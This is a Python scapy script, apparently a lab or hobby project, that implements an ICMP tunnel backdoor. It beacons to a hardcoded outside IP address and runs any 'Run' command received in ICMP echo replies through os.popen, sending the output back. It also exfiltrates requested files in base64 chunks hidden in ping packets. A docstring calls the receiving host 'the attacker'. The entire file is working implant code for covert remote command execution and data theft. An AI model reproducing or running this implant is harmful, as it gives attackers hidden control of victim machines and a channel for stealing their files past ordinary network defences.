from scapy.all import sr,IP,ICMP,Raw,sniff,send
import threading
import time
import os
import base64

ICMP_ID = int(13170)
TTL = int(64)
# Amazon public ip  = 54.145.163.160
DESTINATION_IP = "54.234.55.175" 

INTERFACE = "enp8s0f1"


def Base64Encode(sinput):
    sinput_bytes = sinput.encode("ascii")
    sinput_encoded = base64.b64encode(sinput_bytes)
    return sinput_encoded
 
def Base64Decode(sinput):
    sinput_decoded = base64.b64decode(sinput).decode('ascii')
    return sinput_decoded



def chunker(base64_string):
    chunk_size = 500
    return [base64_string[i:i+chunk_size] for i in range(0, len(base64_string), chunk_size)]




def send_file(filename):
    try:
        with open(filename, "r") as file:
            file_data = file.read()
            chunks = chunker(file_data)
            print(file_data)
            icmp_req_message(f"FILE:{str(filename)}")
            time.sleep(0.5)  
            
            for chunk in chunks:
                icmp_req_message(f"CHUNK:{str(chunk)}")
                time.sleep(0.1)  

            icmp_req_message(f"EOF:{str(filename)}")
            
    except Exception as e:
        icmp_req_message(f"ERROR: Could not send file {filename}. Reason: {str(e)}")


def read_reply(packet):
        if packet[IP].src == DESTINATION_IP and packet[ICMP].type == 0 and packet[Raw].load:
            payload = Base64Decode(packet[Raw].load)
            if payload.startswith("Run "):
                x = payload.split("Run ",1)[1]
                inside_data = os.popen(x)
                output = inside_data.read()
                icmp_req_message(str(output))
            if payload.startswith("Send "):
                filename = payload.split("Send ",1)[1]
                send_file(filename)
            if payload.startswith("Exit"):
                exit() 
        else:
             pass


def icmp_req_message(message):
    """Send the initial message
    to tell the attacker that we are ready.
    The type should be 8 - Its the type of icmp request.
    load - would be the data i want to send
    id =ICMP_ID
    seq?
    """
    #SR
    #packet = (IP(dst=DESTINATION_IP, ttl=TTL)/ICMP(type=8,id=ICMP_ID)/Raw(load="IMREADY"))
    #sr(packet, timeout=0, verbose=0)
    #Send
    Encoded = Base64Encode(message)
    chunks = chunker(Encoded)
    for chunk in chunks:
        send(IP(dst=DESTINATION_IP, ttl=TTL)/ICMP(type=8,id=ICMP_ID)/Raw(load=chunk))

def sniffer():
    while True:
        sniff(prn=read_reply, filter="icmp", store="0")
    #2 options - If we are on NAT - interface - "lo".



def main():
    
    sniffing_thread = threading.Thread(target=sniffer)
    sniffing_thread.start()
    icmp_req_message("IMREADY")
    

if __name__ == "__main__":
    main()

